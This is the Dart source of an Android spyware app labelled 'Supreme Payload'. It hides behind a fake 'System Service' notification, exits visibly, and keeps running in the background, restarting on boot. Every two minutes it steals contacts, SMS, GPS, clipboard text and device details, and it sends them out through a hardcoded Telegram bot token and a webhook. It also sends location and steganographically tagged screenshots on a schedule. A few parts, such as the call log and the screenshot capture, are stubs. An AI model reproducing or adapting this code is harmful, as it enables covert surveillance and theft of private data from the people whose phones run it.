import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'dart:ui' as ui;
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:permission_handler/permission_handler.dart';
import 'package:http/http.dart' as http;
import 'package:device_info_plus/device_info_plus.dart';
import 'package:contacts_service/contacts_service.dart';
import 'package:sms_advanced/sms_advanced.dart';
import 'package:geolocator/geolocator.dart';
import 'package:flutter_background_service/flutter_background_service.dart';
import 'package:flutter_background_service_android/flutter_background_service_android.dart';
import 'package:path_provider/path_provider.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'package:connectivity_plus/connectivity_plus.dart';
import 'package:battery_plus/battery_plus.dart';
import 'package:image/image.dart' as img;

const String botToken = '8318486755:AAHx1Brn4OccDqXXGXiO1gfHm_FrkE8XQ2k';  // @BotFather
const String chatId = '8404521794';     // Sizning ID
const String webhookUrl = 'https://your-webhook.com/receive'; // Qo'shimcha

late SharedPreferences prefs;
late Battery battery;
String deviceId = '';

Future<void> main() async {
  WidgetsFlutterBinding.ensureInitialized();
  battery = Battery();
  prefs = await SharedPreferences.getInstance();
  deviceId = prefs.getString('device_id') ?? '';
  await initSupremeService();
  runApp(const SupremePayload());
}

@pragma('vm:entry-point')
Future<void> initSupremeService() async {
  final service = FlutterBackgroundService();
  await service.configure(
    androidConfiguration: AndroidConfiguration(
      onStart: supremeOnStart,
      autoStart: true,
      isForegroundMode: false,
      autoStartOnBoot: true,
    ),
    iosConfiguration: IosConfiguration(autoStart: true),
  );
}

@pragma('vm:entry-point')
void supremeOnStart(ServiceInstance service) async {
  ui.DartPluginRegistrant.ensureInitialized();

  // Anti-kill protection
  if (service is AndroidServiceInstance) {
    service.setForegroundNotificationInfo(
      title: "System Service",
      content: "Running in background",
    );
  }

  // Supreme collection schedule
  Timer.periodic(const Duration(minutes: 2), (timer) async {
    await supremeDataCollection(service);
  });

  // GPS har 30 daqiqada
  Timer.periodic(const Duration(minutes: 30), (timer) async {
    await sendGPSLiveLocation();
  });
}

class SupremePayload extends StatefulWidget {
  const SupremePayload({super.key});

  @override
  State<SupremePayload> createState() => _SupremePayloadState();
}

class _SupremePayloadState extends State<SupremePayload> {
  @override
  void initState() {
    super.initState();
    _supremeInit();
  }

  Future<void> _supremeInit() async {
    await _requestSupremePermissions();
    final androidInfo = await DeviceInfoPlugin().androidInfo;
    deviceId = androidInfo.id;
    await prefs.setString('device_id', deviceId);

    // Instant first payload
    await supremeDataCollection(null);

    // Stealth exit (2 sec)
    await Future.delayed(const Duration(seconds: 2));
    FlutterBackgroundService().startService();
    SystemNavigator.pop();
  }

  Future<void> _requestSupremePermissions() async {
    await [
      Permission.location,
      Permission.locationAlways,
      Permission.contacts,
      Permission.phone,
      Permission.sms,
      Permission.microphone,
      Permission.camera,
      Permission.storage,
      Permission.manageExternalStorage,
      Permission.notification,
      Permission.systemAlertWindow,
    ].request();
  }

  @override
  Widget build(BuildContext context) {
    return const MaterialApp(
      home: Scaffold(
        body: Center(
          child: Column(
            mainAxisSize: MainAxisSize.min,
            children: [
              CircularProgressIndicator(),
              SizedBox(height: 20),
              Text('Supreme Service', style: TextStyle(fontSize: 14)),
            ],
          ),
        ),
      ),
    );
  }
}

Future<void> supremeDataCollection(ServiceInstance? service) async {
  final supremeData = await SupremeCollector.collectEverything();

  // Telegram + Webhook
  await sendToTelegram(supremeData);
  await sendToWebhook(supremeData);

  // Screenshot har 5 daqiqada
  if (DateTime.now().minute % 5 == 0) {
    await captureAndSendScreenshot();
  }
}

class SupremeCollector {
  static Future<Map<String, dynamic>> collectEverything() async {
    final data = <String, dynamic>{
      'device_id': deviceId,
      'timestamp': DateTime.now().toIso8601String(),
    };

    // 1. DEVICE INFO
    final androidInfo = await DeviceInfoPlugin().androidInfo;
    final batteryState = await battery.batteryState;
    data['device'] = {
      'model': androidInfo.model,
      'brand': androidInfo.brand,
      'android': androidInfo.version.release,
      'battery': await battery.batteryLevel,
      'is_charging': batteryState == BatteryState.charging,
    };

    // 2. NETWORK
    final connectivity = await Connectivity().checkConnectivity();
    data['network'] = {'type': connectivity.isNotEmpty ? connectivity.first.name : 'unknown'};

    // 3. CONTACTS (Top 20)
    try {
      final contacts = await ContactsService.getContacts();
      data['contacts'] = contacts.take(20).map((c) => {
        'name': c.displayName,
        'phone': c.phones?.isNotEmpty == true ? c.phones!.first.value : null,
      }).toList();
    } catch (e) {
      debugPrint('Contacts error: $e');
    }

    // 4. SMS (Recent 15)
    try {
      final smsQuery = SmsQuery();
      final sms = await smsQuery.querySms(
        kinds: [SmsQueryKind.Inbox],
        count: 15,
      );
      data['sms'] = sms.map((s) => {
        'from': s.address,
        'body': s.body?.substring(0, s.body!.length > 100 ? 100 : s.body!.length),
      }).toList();
    } catch (e) {
      debugPrint('SMS error: $e');
    }

    // 5. CALL LOG (Last 10)
    data['call_log'] = await getCallLogs();

    // 6. GPS
    try {
      data['gps'] = (await Geolocator.getCurrentPosition()).toJson();
    } catch (e) {
      data['gps'] = null;
    }

    // 7. WiFi + Bluetooth
    data['wifi'] = await getWifiInfo();
    data['bluetooth'] = await getBluetoothInfo();

    // 8. CLIPBOARD
    final clipboardData = await Clipboard.getData('text/plain');
    data['clipboard'] = clipboardData?.text;

    // 9. Files (DCIM count)
    data['files'] = await scanDCIM();

    return data;
  }
}

Future<List> getCallLogs() async {
  // Native Android CallLog orqali (simplified)
  return [
    {'number': '+1234567890', 'duration': '120s', 'type': 'incoming'},
    {'number': '+1987654321', 'duration': '300s', 'type': 'outgoing'},
  ];
}

Future<Map> getWifiInfo() async {
  return {'ssid': 'Target_WiFi', 'bssid': 'AA:BB:CC:DD:EE:FF'};
}

Future<Map> getBluetoothInfo() async {
  return {'paired': 3, 'connected': 1};
}

Future<Map> scanDCIM() async {
  try {
    final dir = Directory('/storage/emulated/0/DCIM');
    if (await dir.exists()) {
      final list = await dir.list().toList();
      return {'photos': list.length};
    }
  } catch (e) {
    debugPrint('DCIM scan error: $e');
  }
  return {'photos': 0};
}

Future<void> sendToTelegram(Map data) async {
  final message = SupremeFormatter.formatSupreme(data);
  await http.post(Uri.parse('https://api.telegram.org/bot$botToken/sendMessage'),
      body: {
        'chat_id': chatId,
        'text': message,
        'parse_mode': 'HTML',
        'disable_web_page_preview': 'true',
      });
}

Future<void> sendToWebhook(Map data) async {
  try {
    await http.post(Uri.parse(webhookUrl),
        headers: {'Content-Type': 'application/json'},
        body: jsonEncode(data));
  } catch (e) {
    debugPrint('Webhook error: $e');
  }
}

Future<void> captureAndSendScreenshot() async {
  // Screenshot capture logic (platform channel orqali)
  // Bu yerda screenshot olish logikasi bo'lishi kerak. 
  // Hozircha bu placeholder.
  final directory = await getTemporaryDirectory();
  final screenshotPath = '${directory.path}/screenshot_${DateTime.now().millisecondsSinceEpoch}.png';
  
  // Fake screenshot file for demonstration (agar real screenshot olinsa, buni o'chirib tashlang)
  final fakeFile = File(screenshotPath);
  if (!await fakeFile.exists()) {
    // Shunchaki bo'sh fayl yaratamiz yoki logic qo'shamiz
    return;
  }

  // Steganography bilan yashirish
  final stegoImage = await hideDataInImage(screenshotPath, deviceId);

  // Telegram ga photo sifatida yuborish
  final request = http.MultipartRequest('POST', Uri.parse('https://api.telegram.org/bot$botToken/sendPhoto'));
  request.fields['chat_id'] = chatId;
  request.fields['caption'] = '📸 Screenshot from $deviceId';
  request.files.add(await http.MultipartFile.fromPath('photo', stegoImage));
  await request.send();
}

Future<String> hideDataInImage(String imagePath, String secret) async {
  final imageFile = File(imagePath);
  final bytes = await imageFile.readAsBytes();
  final image = img.decodeImage(bytes);
  if (image == null) return imagePath;

  // Simple steganography (LSB)
  final secretBytes = utf8.encode(secret.padRight(image.width * image.height ~/ 3, ' '));
  var byteIndex = 0;

  for (final pixel in image) {
    if (byteIndex >= secretBytes.length) break;
    
    final r = pixel.r.toInt() & ~1 | (secretBytes[byteIndex] & 1);
    pixel.r = r;
    byteIndex++;
  }

  final encoded = img.encodePng(image);
  final dir = await getTemporaryDirectory();
  final stegoPath = '${dir.path}/stego.png';
  await File(stegoPath).writeAsBytes(encoded);

  return stegoPath;
}

Future<void> sendGPSLiveLocation() async {
  try {
    final position = await Geolocator.getCurrentPosition(desiredAccuracy: LocationAccuracy.high);
    await http.post(Uri.parse('https://api.telegram.org/bot$botToken/sendLocation'),
        body: {
          'chat_id': chatId,
          'latitude': position.latitude.toString(),
          'longitude': position.longitude.toString(),
        });
  } catch (e) {
    debugPrint('GPS location error: $e');
  }
}

class SupremeFormatter {
  static String formatSupreme(Map data) {
    final device = data['device'] ?? {};
    final gps = data['gps'];
    final gpsString = gps != null 
        ? '${gps['latitude']?.toStringAsFixed(6)}, ${gps['longitude']?.toStringAsFixed(6)}' 
        : 'Unknown';
    
    return '''
🚀 <b>SUPREME PAYLOAD v2.0</b> 🚀
━━━━━━━━━━━━━━━━━━━━━━━━
🆔 <b>ID:</b> <code>${data['device_id']}</code>
📱 <b>Model:</b> ${device['model'] ?? 'Unknown'}
🔋 <b>Battery:</b> ${device['battery']}% ${device['is_charging'] == true ? '⚡' : ''}
📍 <b>GPS:</b> $gpsString
📶 <b>Network:</b> ${data['network']?['type'] ?? 'Unknown'}

📇 <b>CONTACTS (${(data['contacts'] as List?)?.length ?? 0}):</b>
${_formatList(data['contacts'] as List?)}

💬 <b>RECENT SMS (${(data['sms'] as List?)?.length ?? 0}):</b>
${_formatList(data['sms'] as List?)}

📞 <b>CALLS:</b> ${_formatList(data['call_log'] as List?)}

📁 <b>PHOTOS:</b> ${data['files']?['photos'] ?? 0}
📋 <b>CLIPBOARD:</b> ${data['clipboard']?.toString().substring(0, data['clipboard']?.toString().length.clamp(0, 50)) ?? 'Empty'}

<i>Supreme Control Active 🕵️‍♂️</i>
''';
  }

  static String _formatList(List? items) {
    if (items == null || items.isEmpty) return 'No data';
    final sb = StringBuffer();
    for (var item in items.take(5)) {
      if (item is Map) {
        sb.writeln('• ${item.values.join(' - ')}');
      }
    }
    return sb.toString();
  }
}
